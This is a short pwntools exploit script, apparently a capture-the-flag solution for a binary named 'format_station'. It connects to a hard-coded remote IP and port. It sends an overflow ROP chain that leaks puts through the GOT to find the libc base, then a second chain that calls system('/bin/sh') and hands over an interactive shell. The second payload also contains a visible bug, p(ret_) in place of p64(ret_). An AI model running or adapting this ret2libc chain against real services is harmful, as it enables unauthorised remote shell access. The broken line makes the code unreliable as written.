from pwn import *
from LibcSearcher import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
p = remote('43.108.37.178', 33579)
elf = ELF('./format_station')
rop = ROP(elf)
libc = ELF('./libc.so.6')

# vuln	.text	00000000004012C5	000000F8	000000E8		R	.	.	.	.	.	B	.	.	.
# 0x00000000004011fc : pop rdi ; ret
# 0x000000000040101a : ret
vuln_ = 0x4012C5
pop_rdi = 0x4011fc
ret_ = 0x40101a

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']

payload = flat(b'a' * (0xD0 + 0x8), p64(pop_rdi), p64(puts_got), p64(puts_plt), p64(vuln_))

p.sendafter(b'Send your format beacon:\n', b'1')

p.sendafter(b'Send your access packet:\n', payload)

puts_libc = u64(p.recvline(b'\x7f')[-6:].ljust(8, b'\x00'))
print(puts_libc)

libc_base = puts_libc - libc.sym['puts']
sys_libc = libc_base + libc.sym['system']
str_bin_sh_libc = libc_base + next(libc.search(b'/bin/sh'))

payload2 = flat(b'a' * (0xD0 + 0x8), p(ret_), p64(pop_rdi), p64(str_bin_sh_libc), p64(sys_libc))

p.sendafter(b'Send your format beacon:\n', b'1')
p.sendafter(b'Send your access packet:\n', payload2)
p.interactive()